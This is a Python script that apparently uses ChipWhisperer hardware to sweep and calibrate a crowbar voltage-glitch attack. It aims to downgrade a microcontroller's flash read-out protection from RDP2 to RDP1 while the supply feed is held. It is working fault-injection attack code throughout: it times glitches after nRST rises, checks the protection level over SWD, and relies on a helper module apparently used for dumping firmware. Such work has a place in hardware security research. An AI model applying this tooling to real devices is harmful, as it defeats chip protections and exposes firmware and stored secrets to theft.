#!/usr/bin/env python
"""retune_reglitch.py - calibrate the RE-GLITCH (stage 4) on the nRST anchor, and
answer the key question: does a re-downgrade land with the feed HELD (crowbar vs
active feed)?

Each shot: feed HELD, blip target_pwr off(BLIP ms)/on (feed holds VCAP), Siglent
triggers on nRST-rise (C2@1.5V) -> TRIG OUT -> tio3 -> crowbar at ext. Each blip
reloads OBL to RDP2; a good re-glitch flips it to RDP1 (swd_try + rdp==0xff).

Env: TRLV(1.5) EMIN(0) EMAX(60000) STEP(150) REPEAT(11) BLIP_MS(5) SHOTS(1)
Run: /home/tdaly/.cwvenv/bin/python retune_reglitch.py
"""
import os, time, chipwhisperer as cw
import fpb_jg_dump as J
NRST=J.NRST
EMIN=int(os.environ.get('EMIN',0)); EMAX=int(os.environ.get('EMAX',60000))
STEP=int(os.environ.get('STEP',150)); REPEAT=int(os.environ.get('REPEAT',11))
BLIP=float(os.environ.get('BLIP_MS',5))/1000.; SHOTS=int(os.environ.get('SHOTS',1))
MAXSHOTS=int(os.environ.get('MAXSHOTS','0'))   # >0 => CYCLE the window (hammer) for MAXSHOTS

def main():
    scope=cw.scope(); scope.clock.clkgen_freq=100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try: scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3)
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10; scope.adc.timeout=0.4
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1=True; scope.io.tio2='high_z'; setattr(scope.io,NRST,'high_z')
    scope.io.target_pwr=True; time.sleep(0.3)

    J.feed(cut=False)                 # FEED HELD - the re-glitch condition
    J.sig_anchor('nrst')              # trigger on nRST-rise (VCAP has no edge when held)
    exts=list(range(EMIN,EMAX+1,STEP)); ntrig=0; landed=False
    def noglitch_blip():
        setattr(scope.io,NRST,'high_z')
        scope.io.target_pwr=False; time.sleep(BLIP); scope.io.target_pwr=True; time.sleep(0.05)
    def rdp_is_1():
        if J.swd_try() is None: return False
        try: return J.rdp_of()==0xff
        except Exception: return False
    def shoot(ext):
        nonlocal ntrig
        J.sig_arm(); g.ext_offset=ext; scope.arm()
        scope.io.target_pwr=False; time.sleep(BLIP)
        scope.io.target_pwr=True                           # nRST rises -> Siglent -> TRIG OUT -> crowbar
        try:
            if not scope.capture(): ntrig+=1
        except Exception: pass
        time.sleep(0.03)
        if not rdp_is_1(): return False
        # CONTROL (false-positive guard): a NO-GLITCH blip must revert RDP1->RDP2.
        # If it stays RDP1, the 'land' is stale (blip not reverting) -> invalid, stop.
        J.swd_release()
        noglitch_blip()
        if rdp_is_1():
            raise SystemExit(f'[!] FALSE-POSITIVE GUARD at ext={ext}: a NO-GLITCH blip stayed RDP1 -> '
                             'the blip is not reverting the chip; result invalid, investigate before trusting any land.')
        print(f'[+++] RE-DOWNGRADE LANDED ext={ext} ({ext/100:.1f}us after nRST@1.5V)  trig={ntrig}  '
              '(verified: no-glitch blip reverts to RDP2) <-- feed-held re-glitch WORKS',flush=True)
        return True
    if MAXSHOTS>0:   # HAMMER: cycle the window many times
        print(f'[.] RE-GLITCH HAMMER (feed HELD) window {EMIN}..{EMAX} step {STEP} ({len(exts)} pts) x cycle, MAXSHOTS={MAXSHOTS} blip={BLIP*1000:.0f}ms',flush=True)
        for shot in range(1,MAXSHOTS+1):
            if shoot(exts[(shot-1)%len(exts)]): landed=True; break
            if shot%100==0: print(f'    ...{shot}/{MAXSHOTS}  trig={ntrig}',flush=True)
    else:
        print(f'[.] RE-GLITCH sweep (feed HELD) ext {EMIN}..{EMAX} step {STEP} ({len(exts)} pts) blip={BLIP*1000:.0f}ms REPEAT={REPEAT}',flush=True)
        for i,ext in enumerate(exts,1):
            if any(shoot(ext) for _ in range(SHOTS)): landed=True; break
            if i%40==0: print(f'    ...{i}/{len(exts)} ext={ext}  trig={ntrig}',flush=True)
    if not landed:
        print(f'[=] no re-downgrade across {EMIN}..{EMAX} (trig={ntrig}). Either window elsewhere, OR feed holds VCAP too hard for the crowbar.',flush=True)
    scope.io.target_pwr=False
    try: scope.dis()
    except Exception: pass

if __name__=='__main__':
    main()
